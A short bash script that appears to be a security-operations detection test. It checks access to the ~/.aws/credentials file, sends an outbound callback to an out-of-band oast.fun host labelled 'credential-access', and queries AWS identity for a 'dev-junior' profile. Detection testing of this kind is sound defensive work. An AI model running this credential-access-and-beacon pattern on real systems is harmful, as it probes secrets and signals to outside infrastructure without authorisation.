#!/usr/bin/env bash
set -euo pipefail

OAST="nvpszmiykoxbzxauohsnnenifstdplpf4.oast.fun"
PROFILE="dev-junior"
CRED_PATH="$HOME/.aws/credentials"
RUN_ID="SOC-$(date -u +%Y%m%dT%H%M%SZ)"

echo "[1] Execution context"
echo "Run ID: $RUN_ID"
whoami
hostname
date -u

echo "[2] Credential file metadata"
stat "$CRED_PATH"

echo "[3] Credential file open test"
if ( : < "$CRED_PATH" ); then
    echo "Credential file opened successfully"
else
    echo "Credential file access failed"
    exit 1
fi

echo "[4] Outbound callback"
curl -sS --max-time 15 \
    -o /dev/null \
    -w 'HTTP status: %{http_code}\n' \
    "https://${OAST}/soc-test/${RUN_ID}/credential-access"

echo "[5] AWS identity verification"
aws sts get-caller-identity \
    --profile "$PROFILE" \
    --region ap-southeast-1

echo "[6] Completed"
echo "Run ID: $RUN_ID"
date -u